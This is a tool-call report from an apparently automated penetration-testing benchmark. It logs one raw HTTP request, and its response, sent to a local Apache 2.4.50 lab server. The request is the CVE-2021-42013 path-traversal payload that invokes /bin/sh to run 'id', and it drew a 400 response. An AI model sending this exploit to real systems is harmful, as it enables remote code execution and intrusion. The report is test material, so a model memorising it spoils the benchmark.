# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-1
- **Identifier**: cve_2021_42013_rce_id
- **Call ID**: 3ETYzj9M49EwH17ZrAmCvK3I0E4

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
keyword: uid
method: GET
packet: |
    GET /cgi-bin/.%2e/%2e%2e/%2e%2e/bin/sh?echo;id HTTP/1.1
    Host: 127.0.0.1:32835
    User-Agent: Mozilla/5.0
    Accept: */*
    Connection: close
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32835/cgi-bin/.%2e/%2e%2e/%2e%2e/bin/sh?echo;id (https=false)
[info] request packet (139 bytes):
GET /cgi-bin/.%2e/%2e%2e/%2e%2e/bin/sh?echo;id HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0
Accept: */*
Connection: close


[info] remote 127.0.0.1:32835 is open
[info] dns: 158ns, connect: 181.403µs, server: 1.115677ms, total: 1.702382ms
[info] response: HTTP/1.1 400 Bad Request (body size: 226)
[info] request packet [size:139] saved to /home/djx/yakit-projects/temp/http-request-234839263.txt
[info] response packet [size:406] saved to /home/djx/yakit-projects/temp/http-response-2517538994.txt
[info] response packet (406 bytes):
HTTP/1.1 400 Bad Request
Date: Sun, 31 May 2026 05:11:30 GMT
Server: Apache/2.4.50 (Unix)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 226

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
</body></html>

[info] searching keyword pattern: uid
``````````

## STDERR

(empty)
